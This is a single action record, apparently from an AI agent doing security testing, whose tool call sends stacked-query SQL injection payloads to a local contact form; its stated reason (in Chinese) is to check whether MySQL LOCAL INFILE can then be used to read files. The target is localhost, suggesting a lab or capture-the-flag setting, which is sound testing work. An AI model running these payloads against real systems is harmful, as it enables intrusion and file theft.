# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试 mysqli 是否允许多语句（决定能否用 LOCAL INFILE 读文件）","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"email":"alice@example.com","fullname":"{{params(p)}}","message":"multi-test-1","phone":"1","subject":"S1","submit":""},"fuzztag":true,"max-body-size":500,"method":"POST","regexp-match":"syntax|Fatal error|XPATH","timeout":25,"url":"http://127.0.0.1:32979/send.php","variables":{"p":["Alice'; SELECT SLEEP(2)-- -","Alice'; SELECT 1-- -"]}},"identifier":"test_stacked_queries"}
```

